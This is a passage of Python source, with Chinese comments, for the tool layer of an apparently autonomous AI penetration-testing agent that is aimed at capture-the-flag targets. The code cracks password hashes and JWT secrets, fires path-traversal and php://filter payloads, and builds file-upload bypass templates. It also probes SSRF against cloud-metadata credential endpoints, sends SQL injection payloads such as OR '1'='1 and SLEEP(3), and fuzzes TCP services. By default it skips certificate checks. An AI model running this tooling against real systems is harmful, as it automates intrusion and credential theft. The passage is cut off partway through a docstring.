            else:
                lines.append("secret : 字典里没找到签名密钥（试 wordlist="
                             + (wordlist or "top10k") + " 之外的词，"
                             "或它本来就是 RS256——公钥验签，字典打不动）")
        if warn:
            lines.append("")
            lines += [f"⚠ {w}" for w in warn]
        if isinstance(body, dict):
            inter = {k: v for k, v in body.items()
                     if k in ("exp", "iat", "nbf") and isinstance(v, (int, float))}
            if inter:
                lines.append("")
                lines.append("时间窗：" + ", ".join(
                    f"{k}={_fmt_ts(v)}" for k, v in sorted(inter.items()))
                    + ("（exp 已过 —— 但 alg=none 的题常常不看它）"
                       if "exp" in inter and _fmt_ts(inter["exp"]).startswith("1970")
                       or ("exp" in inter and inter["exp"] < time.time()) else ""))
        return "\n".join(lines)

    def hash_crack(self, digest: str, wordlist: str = "top10k",
                   mode: str = "", timeout: int = 60,
                   session: str = "") -> str:
        """哈希识别 + 字典爆破（P2-1）。hashid 不在镜像里，靠长度+字符集认。

        `hashid` 缺失是实测出来的（`command -v hashid` 为空），所以识别这层
        自己做：长度 + 字符集就够认出 MD5/SHA1/SHA256/SHA512/NTLM/bcrypt
        这些常见形状，认不出就把候选列出来让模型挑。引擎按形状分（探针
        验真）：镜像里的 john 是 CLASSIC 1.9.0——没有 raw MD5/SHA，只认
        crypt 形状；裸哈希走 hashcat（PoCL，纯 CPU 也能跑）。
        """
        d = (digest or "").strip()
        if not d:
            return "hash_crack: missing digest."
        cands = _guess_hash_types(d)
        if not cands:
            return (f"hash_crack: cannot identify {len(d)} chars — "
                    f"{_shape(d)} isn't a common digest shape. Pass `mode=` "
                    f"(hashcat mode number) or `fmt=` to john's format name.")
        wl = self._wordlist(wordlist)
        lines = [f"{len(d)} chars, {_shape(d)}",
                 "candidates: " + ", ".join(c for c, _ in cands)]
        if not wl:
            lines.append(f"(wordlist {wordlist!r} not found — "
                         f"pass a path via wordlist=)")
            return "\n".join(lines)
        cracked: list = []
        for name, fmt in cands[:3]:
            engine, param = _crack_engine(fmt)
            got = ""
            if engine == "john":
                got = self._john_crack(d, wl, fmt, timeout, session)
                if not got:
                    # john 打不动就用 hashcat 同形状再试一次（模式号都在）
                    mode = _FMT_TO_MODE.get(fmt)
                    if mode is not None:
                        got = self._hashcat_crack(d, wl, mode, timeout,
                                                  session)
            elif engine == "hashcat":
                got = self._hashcat_crack(d, wl, param, timeout, session)
            if got:
                cracked.append(f"{name} [{engine}] -> {got}")
        if cracked:
            lines.append("")
            lines.append("cracked:")
            lines += ["  " + c for c in cracked]
            return "\n".join(lines)
        lines.append("")
        lines.append("no hit in the wordlist — the password is not in "
                     f"{os.path.basename(wl)}; try a bigger wordlist, or a "
                     f"rule/mutation (`shell` with john --rule=... or "
                     f"hashcat -r).")
        return "\n".join(lines)

    def _hashcat_crack(self, digest: str, wordlist: str, mode: int,
                       timeout: int, session: str) -> str:
        """hashcat 单模式爆破，回破出来的明文（"" = 没破出来）。

        与 _john_crack 同一套判据：结果靠事后的 `--show` 认，不靠返回值。
        探针验真：镜像里的 hashcat 6.2.6 走 PoCL，纯 CPU 盒子也能跑；
        `--force` 两份报告说法不一（一份免、一份必须），带上它都成立。
        top10k 字典破 MD5 热跑不到一秒（冷启动 ~25s 是设备初始化）。
        """
        import tempfile
        try:
            fd, path = tempfile.mkstemp(prefix="qzzhash", suffix=".txt")
            with os.fdopen(fd, "w", encoding="utf-8") as fh:
                fh.write(digest.strip() + "\n")
        except OSError:
            return ""
        try:
            # `--force`：两份探针报告在这条上打架（一份说 PoCL 不用、
            # 一份实证必须），都兜住——带上它两种情况都对，只是少一句
            # 设备警告。冷启动 ~25s（PoCL 设备初始化）算在 timeout 里。
            self._ext_run(["hashcat", "-m", str(mode), "-a", "0", "--force",
                           path, wordlist],
                          timeout=timeout, session=session, gate=False)
            res = self._ext_run(["hashcat", "-m", str(mode), "--show", path],
                                timeout=timeout, session=session, gate=False)
        finally:
            try:
                os.unlink(path)
            except OSError:
                pass
        for line in (res or "").splitlines():
            line = line.strip()
            if not line or ":" not in line:
                continue
            left, right = line.split(":", 1)
            if left.strip().lower() == digest.strip().lower() and right.strip():
                return right.strip()
        return ""

    def _john_crack(self, digest: str, wordlist: str, fmt: str,
                    timeout: int, session: str) -> str:
        """john 单条 format 爆破，回破出来的明文（"" = 没破出来）。

        john 把结果写进 ~/.john/john.pot 而**不是** stdout——stdout 只说
        "loaded ... OK"。所以判成功靠事后的 `--show`，不靠返回值；
        pot 里可能存着上一轮的旧结果，所以先记下跑之前的键集合，
        只认新增的那条。
        """
        import tempfile
        try:
            fd, path = tempfile.mkstemp(prefix="qzzhash", suffix=".txt")
            with os.fdopen(fd, "w", encoding="utf-8") as fh:
                fh.write(digest.strip() + "\n")
        except OSError:
            return ""
        before = _john_pot_keys()
        try:
            self._ext_run(["john", f"--format={fmt}", f"--wordlist={wordlist}",
                           path],
                          timeout=timeout, session=session, gate=False)
            res = self._ext_run(["john", f"--format={fmt}", "--show", path],
                                timeout=timeout, session=session, gate=False)
        finally:
            try:
                os.unlink(path)
            except OSError:
                pass
        for line in (res or "").splitlines():
            line = line.strip()
            if not line or ":" not in line:
                continue
            left, right = line.split(":", 1)
            if left.strip() == digest.strip() and right.strip():
                return right.strip()
        return ""

    # ------------------------------------------------- 第八十一轮：四件新武器
    # 用户审计八十一轮：c-02 路径穿越、a-15 上传绕过、d-06 SSRF 元数据、
    # 二进制 6/13——共同点是「打法已知、手慢」：模型得徒手拼几十条请求。
    # 这四件把整套打法压成一次调用，缺哪层就明说哪层。

    def lfi_probe(self, url: str, param: str = "", timeout: int = 8,
                  session: str = "") -> str:
        """路径穿越 / 文件读取探针（c-02 `?path=` 的教训）。

        一套 payload 全打：../ 穿越深度 1-6、编码变体（..%2f / %2e%2e/ /
        ....// / 双编码）、php://filter base64 读、绝对路径（/etc/passwd、
        /proc/self/environ、/flag…）。判据：root:*:0:0（passwd 形状）、
        flag{...}、filter 输出 base64 解码后见 php/flag。param 不给就先扫
        URL 现有 query 键；一个键都没有就按路径追加试。总墙钟封顶 ~60s+，
        40 条请求不许吃满本题预算。
        """
        url = (url or "").strip()
        if not url:
            return "lfi_probe: missing url."
        if "://" not in url:
            url = "http://" + url
        param = (param or "").strip()
        per_to = max(1, min(int(timeout or 8), 8))
        t_end = time.time() + max(60, per_to * 10)
        st0, _h0, body0 = self._http_raw(url, per_to, session=session)
        lines = [f"lfi_probe {url}"
                 + (f" param={param}" if param else "")
                 + f" — baseline status={st0} len={len(body0)}"]
        keys: list = []
        if param:
            keys = [param]
        else:
            try:
                qs = urllib.parse.urlsplit(url).query
                keys = [k for k, _ in
                        urllib.parse.parse_qsl(qs, keep_blank_values=True)][:6]
            except ValueError:
                keys = []
        hits: list = []
        n_req = 0
        for payload in _lfi_payloads():
            if time.time() > t_end or n_req >= 42:
                break
            tried = ([_url_set_query(url, k, payload) for k in keys]
                     if keys else
                     [url.rstrip("/") + "/" + payload.lstrip("/")])
            for probe_url in tried:
                if time.time() > t_end or n_req >= 42:
                    break
                n_req += 1
                st, _hd, body = self._http_raw(probe_url, per_to,
                                               session=session)
                ev = _lfi_evidence(body, payload)
                if (not ev and st == 200 and body and body != body0
                        and len(body) > max(400, len(body0) * 2)):
                    ev = (f"body grew {len(body0)}->{len(body)} "
                          f"(no passwd/flag shape — worth a look)")
                if ev:
                    hits.append(f"HIT [{payload[:60]}] -> {ev[:220]}")
                    break
            if len(hits) >= 6:
                break                           # 证据够了，别把靶子打疼
        # 第八十三轮审计：GET-only 漏面——有的靶子参数从 POST body /
        # php://input 读。前 3 条 payload 换 POST 再打一轮（+6 请求，
        # 墙钟仍被 t_end 封顶）。cookie/header 已随 _http_raw 的会话
        # 口径带上。注意不看 n_req——GET 档打完 42 发正是最该补 POST
        # 的时候（靶子只认 body 不认 query）。
        if not hits and keys:
            for payload in ("../etc/passwd", "/etc/passwd", "php://input"):
                if time.time() > t_end:
                    break
                for k in keys[:2]:
                    if time.time() > t_end:
                        break
                    n_req += 1
                    _form = urllib.parse.urlencode({k: payload}).encode()
                    st, _hd, body = self._http_raw(
                        url, per_to, method="POST", data=_form,
                        headers={"Content-Type":
                                 "application/x-www-form-urlencoded"},
                        session=session)
                    ev = _lfi_evidence(body, payload)
                    if ev:
                        hits.append(f"HIT [POST {k}={payload[:40]}] "
                                    f"-> {ev[:200]}")
                        break
                if len(hits) >= 6:
                    break
        lines.append(f"{n_req} request(s) fired.")
        if hits:
            lines += ["", "hits:"] + ["  " + h for h in hits]
        else:
            lines.append("no hit — the param may not read files; try "
                         "web_forms (form surface), dir_scan (hidden paths), "
                         "or cve_match (component known-file-read).")
        return "\n".join(lines)

    def web_forms(self, url: str, timeout: int = 10, session: str = "") -> str:
        """表单解析（a-15 upload.php / 登录墙的教训）：猜字段之前先看页面。

        <form>/input/select/textarea 全摊平——method/action/hidden CSRF/
        勾选项，每张表再给一条现成的 http 提交模板。上传/登录/搜索类题
        的第一站：字段名、隐藏域、按钮 name 一次看清。
        """
        url = (url or "").strip()
        if not url:
            return "web_forms: missing url."
        if "://" not in url:
            url = "http://" + url
        st, _hd, body = self._http_raw(url, max(1, min(int(timeout or 10), 20)),
                                       session=session)
        if st == 0:
            return f"web_forms: {url} did not answer (status=0) — is the port alive?"
        if st >= 400:
            return (f"web_forms: {url} -> status {st}; the page itself may "
                    f"need auth first (see cve_match / default creds).")
        forms = _parse_forms(body, url)
        if not forms:
            return (f"web_forms: {url} (status {st}) has no <form> — try "
                    f"dir_scan for hidden pages, or lfi_probe if a param "
                    f"carries paths.")
        out = [f"web_forms {url} — status {st}, {len(forms)} form(s):"]
        for i, f in enumerate(forms[:8], 1):
            out.append("")
            out.append(f"form #{i}: method={f['method'].upper()} "
                       f"action={f['action']}")
            fields = f["fields"]
            if fields:
                out.append("  fields: " + ", ".join(
                    (f"{n}[{t}]" + (f"={v[:24]}" if v else ""))
                    for n, t, v in fields[:16]))
            else:
                out.append("  fields: (none)")
            if f.get("csrf"):
                out.append("  hidden/CSRF: "
                           + ", ".join(f"{n}={v[:32]}" for n, v in f["csrf"][:6]))
            if f["method"].upper() == "GET":
                qs = "&".join(f"{urllib.parse.quote_plus(n)}="
                              f"{urllib.parse.quote_plus(v or 'REPLACE')}"
                              for n, _t, v in fields[:16] if n)
                out.append(f"  fire: http method=GET url={f['action']}"
                           + (f"?{qs}" if qs else ""))
            else:
                # 第八十三轮审计：file 字段给现成 files= 模板——http 工具
                # 本来就支持 multipart（_encode_multipart），schema 也开了
                # files 参数；旧版只丢一句「shell 里 curl -F」，模型经常
                # 就此卡死。文本字段（CSRF 等）一并进 multipart。
                file_fields = [n for n, t, _v in fields if t == "file" and n]
                other_fields = [(n, v) for n, t, v in fields
                                if n and t != "file"]
                if file_fields:
                    mp = [f'"{n}": ["{n}.phtml", "FILE-CONTENT"]'
                          for n in file_fields[:3]]
                    mp += [f'"{n}": "{v[:24]}"' for n, v in other_fields[:4]]
                    out.append("  file fields: " + ", ".join(file_fields[:4])
                               + " — upload-bypass checklist: rename to "
                                 ".phtml/.php5/.phar; .htaccess/.user.ini; "
                                 "double ext x.php.jpg (AddHandler); "
                                 "GIF89a header + PHP body; MIME image/php; "
                                 "%00 truncation (old PHP)")
                    out.append(f"  fire: http method=POST url={f['action']} "
                               "files={%s}" % ", ".join(mp))
                    continue
                qs = "&".join(f"{urllib.parse.quote_plus(n)}="
                              f"{urllib.parse.quote_plus(v or 'REPLACE')}"
                              for n, _t, v in fields[:16] if n)
                if qs:
                    out.append(f"  fire: http method=POST url={f['action']} "
                               f'body="{qs}"')
                else:
                    out.append(f"  fire: http method=POST url={f['action']}")
        if len(forms) > 8:
            out.append(f"... {len(forms) - 8} more form(s) omitted.")
        return "\n".join(out)

    def bin_triage(self, target: str, timeout: int = 40, session: str = "") -> str:
        """二进制分诊（二进制 6/13 的教训）：类型→保护→符号→字符串→ROP。

        target 给本地路径或 http(s) URL（先下载进 workdir）。每步独立降级：
        file/checksec/readelf/nm/strings/ROPgadget 缺哪个就说哪个 not
        installed，剩下几样出几样——一次调用，缺多少层给多少层的结论。
        """
        target = (target or "").strip()
        if not target:
            return "bin_triage: missing target (path or URL)."
        path = target
        if target.lower().startswith(("http://", "https://")):
            st, _hd, body = self._http_raw(
                target, max(5, min(int(timeout or 40), 30)), session=session)
            if st == 0 or not body:
                return (f"bin_triage: download {target} failed "
                        f"(status={st}, {len(body)} bytes).")
            name = os.path.basename(urllib.parse.urlsplit(target).path) or "download.bin"
            path = os.path.join(self.workdir,
                                "bintriage_" + _key(target)[:8] + "_" + name)
            try:
                with open(path, "w", encoding="utf-8", errors="replace") as fh:
                    fh.write(body)
            except OSError as e:
                return f"bin_triage: cannot save to workdir: {e}"
        elif not os.path.isfile(path):
            return f"bin_triage: {target} is not a file here (and not a URL)."
        try:
            size = os.path.getsize(path)
        except OSError:
            size = 0
        lines = [f"bin_triage {path} ({size} bytes) — magic: {_sniff_magic(path)}"]
        to = max(1, int(timeout or 40))
        if self._which("file"):
            res = _ext_out(self._ext_run(["file", "-b", path],
                                         timeout=to, session=session, gate=False))
            lines.append("file: " + (res.strip().splitlines()[0][:160]
                                     if res.strip() else "(empty)"))
        else:
            lines.append("file: not installed here (magic sniff above stands)")
        if self._which("checksec"):
            res = _ext_out(self._ext_run(["checksec", "--file=" + path],
                                         timeout=to, session=session, gate=False))
            keep = [l.strip() for l in res.splitlines()
                    if any(k in l for k in ("RELRO", "Stack", "NX", "PIE",
                                            "RUNPATH", "Fortify", "Canary"))]
            lines.append("checksec: " + ("; ".join(keep[:6])
                                         if keep else (res.strip()[:160] or "(empty)")))
        else:
            lines.append("checksec: not installed here — shell fallback: "
                         "python3 -c \"from pwn import *; "
                         f"print(checksec('{path}'))\"")
        if self._which("readelf"):
            res = _ext_out(self._ext_run(["readelf", "-h", path],
                                         timeout=to, session=session, gate=False))
            keep = [l.strip() for l in res.splitlines()
                    if l.strip().startswith(("Type:", "Machine:", "Entry point"))]
            if keep:
                lines.append("elf: " + " | ".join(keep[:4]))
        if self._which("nm"):
            res = _ext_out(self._ext_run(["nm", path],
                                         timeout=to, session=session, gate=False))
            syms = [l for l in res.splitlines() if re.search(r"\s[TtWwiI]\s", l)]
            interesting = [l.strip() for l in syms
                           if re.search(r"(?i)\b(main|win|flag|vuln|system|"
                                        r"exec|secret|backdoor|menu)\b", l)]
            lines.append(f"nm: {len(syms)} symbols"
                         + ("; interesting: "
                            + ", ".join(x.split()[-1] for x in interesting[:12])
                            if interesting else ""))
        if self._which("strings"):
            res = _ext_out(self._ext_run(["strings", "-n", "6", path],
                                         timeout=to, session=session, gate=False))
            allstr = [l.strip() for l in res.splitlines() if l.strip()]
            flaghits = [s for s in allstr if _FLAG_RE.search(s)][:5]
            kw = [s for s in allstr
                  if re.search(r"(?i)(pass|word|key|secret|token|flag|http|"
                               r"\.php|login|admin|bin/)", s)][:15]
            lines.append(f"strings: {len(allstr)} runs (>=6 chars)")
            if flaghits:
                lines.append("  flag-shaped: " + " | ".join(x[:80] for x in flaghits))
            if kw:
                lines.append("  keywords: " + " | ".join(x[:60] for x in kw))
        if self._which("ROPgadget"):
            res = _ext_out(self._ext_run(["ROPgadget", "--binary", path],
                                         timeout=to, session=session, gate=False))
            gadgets = [l for l in res.splitlines()
                       if " : " in l and not l.startswith("[")]
            lines.append(f"ROPgadget: {len(gadgets)} gadgets")
            poppers = [g.strip() for g in gadgets
                       if re.search(r"pop (rdi|rsi|rdx|rax)", g)][:8]
            if poppers:
                lines.append("  poppers: " + " | ".join(x[:70] for x in poppers))
        else:
            lines.append("ROPgadget: not installed here — skip ROP or "
                         "shell-pip it; strings/symbols above still stand.")
        return "\n".join(lines)

    def ssrf_meta(self, url: str, param: str = "", timeout: int = 8,
                  session: str = "") -> str:
        """SSRF → 云元数据（d-06 的教训）：双向探。

        ① 直连各元数据源（agent 自己的容器可能恰好在云上）；
        ② 把目标 URL 的每个 query 键换成元数据 URL 再发——哪个键回的是
        元数据内容，哪个就是 SSRF 注入点。命中后凭据/角色名常是下一跳。
        """
        url = (url or "").strip()
        if not url:
            return "ssrf_meta: missing url."
        if "://" not in url:
            url = "http://" + url
        per_to = max(1, min(int(timeout or 8), 10))
        _st, _hd, base_body = self._http_raw(url, per_to, session=session)
        out = [f"ssrf_meta {url} — baseline status={_st} len={len(base_body)}"]
        hits = 0
        for name, src, hdrs in _META_SOURCES:
            st, _h, body = self._http_raw(src, per_to, headers=hdrs,
                                          session=session)
            if st == 200 and body.strip():
                hits += 1
                fm = _FLAG_RE.search(body)
                out.append(f"DIRECT {name}: status=200 len={len(body)}"
                           + (f" FLAG {fm.group(0)}" if fm else "")
                           + " body: " + body.strip()[:120].replace("\n", " "))
        keys: list = []
        if param:
            keys = [param]
        else:
            try:
                qs = urllib.parse.urlsplit(url).query
                keys = [k for k, _ in
                        urllib.parse.parse_qsl(qs, keep_blank_values=True)][:6]
            except ValueError:
                keys = []
        if not keys:
            out.append("no query params on the target URL to swap — "
                       "pass param= explicitly.")
        for k in keys:
            for name, src, hdrs in _META_SOURCES:
                probe = _url_set_query(url, k, src)
                st, _h, body = self._http_raw(probe, per_to, headers=hdrs,
                                              session=session)
                if st == 200 and body.strip() and body != base_body:
                    hits += 1
                    fm = _FLAG_RE.search(body)
                    out.append(f"VIA ?{k}= -> {name}: status=200 "
                               f"len={len(body)}"
                               + (f" FLAG {fm.group(0)}" if fm else "")
                               + " body: " + body.strip()[:160].replace("\n", " "))
                    break                       # 一个键中一次就够，别刷屏
        if not hits:
            out.append("no metadata hit — endpoint may not fetch URLs; try "
                       "POST body / headers / other params, or the flag is "
                       "elsewhere entirely.")
        else:
            out.append(f"{hits} hit(s) — metadata creds/role names often "
                       f"unlock the next hop; report_flag anything flag-shaped.")
        return "\n".join(out)

    # ------------------------------------- 第八十三轮：sqli / proto 两件
    # SQLi 自动化层缺位（弱模型一定漏）+ f1/f2 协议题只会反复 tcp——
    # 与 lfi_probe 同规格：零 LLM 成本，一次调用出一页结论。
    _SQLI_ERR_RE = re.compile(
        r"(?i)(sql syntax|mysql_|pg_query|sqlite3?|unclosed quotation|"
        r"quoted string|ora-\d|syntax error|warning mysql|fatal error|"
        r"you have an error in your sql)")

    def sqli_probe(self, url: str, param: str = "", timeout: int = 8,
                   session: str = "") -> str:
        """轻量 SQL 注入探针：引号报错 / 布尔盲注 / 时间盲注三发见分晓。

        ① 值后加引号 -> 报错形状（syntax/mysql/warning…）= error-based；
        ② ' OR '1'='1 vs ' OR '1'='2（数字参数用 AND 1=1/1=2）-> 两发 body
           差异明显 = boolean-based；
        ③ ' AND SLEEP(3)-- - / pg_sleep -> 单发耗时 >=2.5s = time-based。
        param 不给就扫 URL 现有 query 键（封顶 4 个）。命中给证据行，
        全空指向 sqlmap_scan 深扫。每参数 ~4 发，总请求封顶 14。
        """
        url = (url or "").strip()
        if not url:
            return "sqli_probe: missing url."
        if "://" not in url:
            url = "http://" + url
        per_to = max(1, min(int(timeout or 8), 12))
        t_end = time.time() + max(20, per_to * 2)
        st0, _h0, body0 = self._http_raw(url, per_to, session=session)
        lines = [f"sqli_probe {url}"
                 + (f" param={param}" if param else "")
                 + f" — baseline status={st0} len={len(body0)}"]
        keys: list = []
        if param:
            keys = [param]
        else:
            try:
                qs = urllib.parse.urlsplit(url).query
                keys = [k for k, _ in
                        urllib.parse.parse_qsl(qs, keep_blank_values=True)][:4]
            except ValueError:
                keys = []
        if not keys:
            lines.append("no query params — pass param= explicitly.")
            return "\n".join(lines)
        hits: list = []
        n_req = 0
        for k in keys:
            if time.time() > t_end or n_req >= 14:
                break
            base_val = ""
            try:
                qs = urllib.parse.parse_qsl(
                    urllib.parse.urlsplit(url).query, keep_blank_values=True)
                base_val = next((v for kk, v in qs if kk == k), "")
            except ValueError:
                pass
            numeric = base_val.strip().lstrip("-").isdigit()
            # ① 引号报错
            n_req += 1
            uq = _url_set_query(url, k, base_val + ("'" if not numeric else "'"))
            st, _h, body = self._http_raw(uq, per_to, session=session)
            if (self._SQLI_ERR_RE.search(body) or st >= 500
                    or (st != st0 and len(body) < len(body0) // 2 + 40)):
                hits.append(f"ERROR-BASED ?{k}=' -> status={st}, "
                            f"body {len(body0)}->{len(body)} "
                            f"(marker: {(self._SQLI_ERR_RE.search(body) or ['?'])[0] if self._SQLI_ERR_RE.search(body) else 'shape'})")
            if time.time() > t_end or n_req >= 14:
                continue
            # ② 布尔盲注
            if numeric:
                ua, ub = (_url_set_query(url, k, base_val + " AND 1=1"),
                          _url_set_query(url, k, base_val + " AND 1=2"))
            else:
                ua, ub = (_url_set_query(url, k, base_val + "' OR '1'='1"),
                          _url_set_query(url, k, base_val + "' OR '1'='2"))
            n_req += 1
            _sa, _ha, ba = self._http_raw(ua, per_to, session=session)
            n_req += 1
            _sb, _hb, bb = self._http_raw(ub, per_to, session=session)
            if _sa == _sb and abs(len(ba) - len(bb)) > 40:
                hits.append(f"BOOLEAN-BASED ?{k}= -> true/false bodies "
                            f"differ {len(ba)} vs {len(bb)} (status {_sa})")
            elif _sa != _sb and (len(ba) > len(bb) + 40 or len(bb) > len(ba) + 40):
                hits.append(f"BOOLEAN-BASED ?{k}= -> true/false bodies "
                            f"differ {len(ba)} vs {len(bb)} (status {_sa}/{_sb})")
            if time.time() > t_end or n_req >= 14:
                continue
            # ③ 时间盲注（mysql SLEEP / pg_sleep 各一发，谁慢算谁）
            for fn in ("SLEEP(3)", "pg_sleep(3)"):
                if time.time() > t_end or n_req >= 14:
                    break
                n_req += 1
                ut = _url_set_query(
                    url, k, base_val + ("' AND " if not numeric else " AND ")
                    + fn + "-- -")
                t0 = time.time()
                _st, _h, _b = self._http_raw(ut, per_to, session=session)
                el = time.time() - t0
                if el >= 2.5:
                    hits.append(f"TIME-BASED ?{k}= {fn} -> {el:.1f}s "
                                f"(status {_st})")
                    break
        lines.append(f"{n_req} request(s) fired.")
        if hits:
            lines += ["", "hits:"] + ["  " + h for h in hits[:6]]
            lines.append("next: sqlmap_scan for the full pass "
                         "(--batch --technique=BEUST), or hand-craft payloads.")
        else:
            lines.append("no injection shape — try sqlmap_scan anyway "
                         "(level 2+ finds second-order), or the param is "
                         "not injectable; move on.")
        return "\n".join(lines)

    _PROTO_PROBES = ("HELP", "LIST", "STATUS", "INFO", "VERSION",
                     "GET", "PUT", "AUTH", "PING")

    def proto_sweep(self, host: str, port, timeout: int = 8,
                    session: str = "") -> str:
        """自定义 TCP 服务分诊（f1/f2 协议题的教训）。

        bin_triage 只管文件；协议题的打法是「一字节一字节喂」。这里把
        第一轮侦察压成一次调用：空 payload 读 banner，然后逐个发
        HELP/LIST/STATUS/INFO/VERSION/GET/PUT/AUTH/PING/空行/长行/单字节，
        每个探词记一行首响应；最后小结哪些词有应答、连接是否被关。
        模型看完这张表就知道该跟服务说什么话，而不是盲发 tcp。
        """
        host = (host or "").strip()
        try:
            port = int(port)
        except (TypeError, ValueError):
            return "proto_sweep: port must be an integer."
        if not host:
            return "proto_sweep: missing host."
        t_end = time.time() + max(6, min(int(timeout or 8), 20))
        lines = [f"proto_sweep {host}:{port}"]
        try:
            sock = socket.create_connection((host, port),
                                            timeout=max(2, int(timeout or 8)))
        except OSError as e:
            return f"proto_sweep: connect failed: {e}"
        sock.settimeout(max(2, int(timeout or 8)))
        answered: list = []
        try:
            # banner：先收一口（有些服务连上来就说）
            try:
                banner = sock.recv(4096).decode("utf-8", "replace")
            except (OSError, socket.timeout):
                banner = ""
            if banner.strip():
                lines.append("banner: " + banner.strip()[:160]
                             .replace("\n", " | "))
            probes = list(self._PROTO_PROBES) + ["", "A" * 80, "x"]
            for word in probes:
                if time.time() > t_end:
                    lines.append(f"... budget out after "
                                 f"{len(answered)} answered probe(s)")
                    break
                payload = (word + "\n") if word else ("\n" if word == ""
                                                      else word + "\n")
                try:
                    sock.sendall(payload.encode())
                except OSError as e:
                    lines.append(f"  {word or '(empty)':<8} -> send failed: {e}")
                    break
                try:
                    resp = sock.recv(4096).decode("utf-8", "replace")
                except (OSError, socket.timeout):
                    resp = ""
                if resp.strip():
                    answered.append(word or "(empty)")
                    lines.append(f"  {word or '(empty)':<8} -> "
                                 + resp.strip()[:140].replace("\n", " | "))
                else:
                    lines.append(f"  {word or '(empty)':<8} -> (no reply)")
            # 长度/格式边界：再来一发超长行看会不会炸/截断
            if time.time() < t_end:
                try:
                    sock.sendall(("Z" * 512 + "\n").encode())
                    resp = sock.recv(4096).decode("utf-8", "replace")
                    lines.append("  (512B line) -> "
                                 + (resp.strip()[:120].replace("\n", " | ")
                                    if resp.strip() else "(no reply)"))
                except OSError:
                    pass
        finally:
            try:
                sock.close()
            except OSError:
                pass
        if answered:
            lines.append(f"summary: {len(answered)} probe(s) answered "
                         f"({', '.join(answered[:8])}) — the service speaks "
                         f"these words; keep the session (tcp session=) and "
                         f"build on them.")
        else:
            lines.append("summary: nothing answered — binary protocol? "
                         "try tcp with encoding=hex, or send nothing and "
                         "just read the banner.")
        return "\n".join(lines)

    # ------------------------------------------------------------- 状态盒
    def _http_raw(self, url: str, timeout: int = 8, method: str = "GET",
                  data: bytes | str | None = None,
                  headers: dict | None = None, session: str = "") -> tuple:
        """第八十三轮审计：扩展层这批工具的公共 HTTP 口径——与 tools.http
        同规格，不再各自裸奔。

        旧 _http_get 的三个坑（用户审计原话）：
          ① urlopen 默认校验证书，不读 http_verify —— 自签靶场上
             lfi_probe/web_forms/ssrf_meta 全部 status=0，形同虚设；
          ② 不带 cookie jar —— session 形参收了没用，登录后才能访问的
             LFI/表单打不了；
          ③ 只有 GET —— POST body / 自定义 headers 无从表达。
        这里一次补齐：http_verify=False（默认）挂不校验 context；cookie
        jar 按 (session, netloc) 键控（跨调用保持、跨题不串味）；支持
        method/data/headers。永不抛：status 0 = 连接级失败。
        """
        req = urllib.request.Request(url, headers=dict(headers or {}),
                                     method=method, data=data)
        req.add_header("User-Agent", "Mozilla/5.0 (qzz-agent)")
        netloc = urllib.parse.urlparse(url).netloc
        ckey = (session or "_", netloc)
        jar: http.cookiejar.CookieJar | None = None
        try:
            with self._cookies_lock:
                jar = self._cookie_jars.get(ckey)
                if jar is None:
                    jar = http.cookiejar.CookieJar()
                    self._cookie_jars[ckey] = jar
        except Exception:                                   # noqa: BLE001
            jar = http.cookiejar.CookieJar()
        handlers = [urllib.request.HTTPCookieProcessor(jar)]
        opener = urllib.request.build_opener(*handlers)
        if not getattr(self, "http_verify", False):
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            opener = urllib.request.build_opener(
                urllib.request.HTTPSHandler(context=ctx), *handlers)
        try:
            with opener.open(req, timeout=max(1, int(timeout))) as r:
                raw = r.read(400_000)
                hdrs = ({k.lower(): v for k, v in r.headers.items()}
                        if r.headers else {})
                return (int(getattr(r, "status", 0) or 0), hdrs,
                        _decode_body(raw, hdrs.get("content-type", "")))
        except urllib.error.HTTPError as e:
            try:
                raw = e.read(400_000)
            except Exception:                               # noqa: BLE001
                raw = b""
            hdrs = ({k.lower(): v for k, v in e.headers.items()}
                    if e.headers else {})
            return (int(e.code or 0), hdrs,
                    _decode_body(raw, hdrs.get("content-type", "")))
        except Exception:                                   # noqa: BLE001
            return 0, {}, ""                                # URLError/超时/垃圾 URL

    def _ext_state(self) -> dict:
        """扩展层的可变状态（监听 socket、持久 bash）。

        惰性建而不是塞进 __init__：__init__ 已经有十几个参数、两条构造路径
        （driver.py 与 pentest.py），再加一堆 `self._x = {}` 会让"谁初始化了
        什么"更难追。键约定 `listen:<session>:<port>` / `sh:<session>`。
        """
        st = getattr(self, "_ext_states", None)
        if st is None:
            st = {}
            try:
                object.__setattr__(self, "_ext_states", st)
            except (AttributeError, TypeError):
                pass
            self.__dict__["_ext_states"] = st
        return st


# --------------------------------------------------------------- 小工具
def _scrub_env_local() -> dict:
    """与 tools.scrub_env 同一口径（BENCHMARK_* / AGENT_API_KEY 不外泄）。"""
    return {k: v for k, v in os.environ.items()
            if not k.startswith(("BENCHMARK_", "AGENT_API_KEY"))}


def _read_some(conn, timeout: int) -> bytes:
    """非阻塞收一波字节（有数据就读，没有就返回已收的）。"""
    import socket as _socket
    chunks: list = []
    conn.settimeout(min(3, max(1, int(timeout))))
    deadline = time.time() + max(1, int(timeout))
    while time.time() < deadline:
        try:
            b = conn.recv(65536)
        except (_socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not b:
            break
        chunks.append(b)
        if sum(len(c) for c in chunks) > 60000:
            break
    return b"".join(chunks)


def _read_until(proc, marker: str, timeout: int):
    """从常驻 bash 的 stdout 读到哨兵行为止。返回全文；超时返回 None。

    逐字节读会 syscall 到疯；这里按块读并自己缓冲。哨兵一定单独成行，
    所以按行扫就够——不必处理"半行里含哨兵"的怪形状。

    哨兵形状是 `marker + rc + __END__`（rc 是退出码）——判据必须与
    shell_session 里 printf 出来的行一致；早先这里找的是
    `marker + __END__` 字面量，与带 rc 的输出永远差一个数字，
    于是命令成功了也报"timed out"。
    """
    import select
    sentinel = re.compile(re.escape(marker) + r"-?\d+__END__")
    deadline = time.time() + max(1, int(timeout))
    buf = ""
    while time.time() < deadline:
        wait = max(0.0, min(0.5, deadline - time.time()))
        try:
            ready, _, _ = select.select([proc.stdout], [], [], wait)
        except (OSError, ValueError):
            ready = [proc.stdout]
        if ready:
            chunk = os.read(proc.stdout.fileno(), 65536)
            if not chunk:
                return buf if sentinel.search(buf) else None
            buf += chunk.decode("utf-8", "replace")
            if sentinel.search(buf):
                return buf
    return buf if sentinel.search(buf) else None


def _split_sentinel(text: str, marker: str):
    """切掉哨兵行，回 (正文, 退出码)。哨兵找不到就 (原文, None)。

    与 _read_until 同一判据：`marker + rc + __END__`。正文从哨兵行的
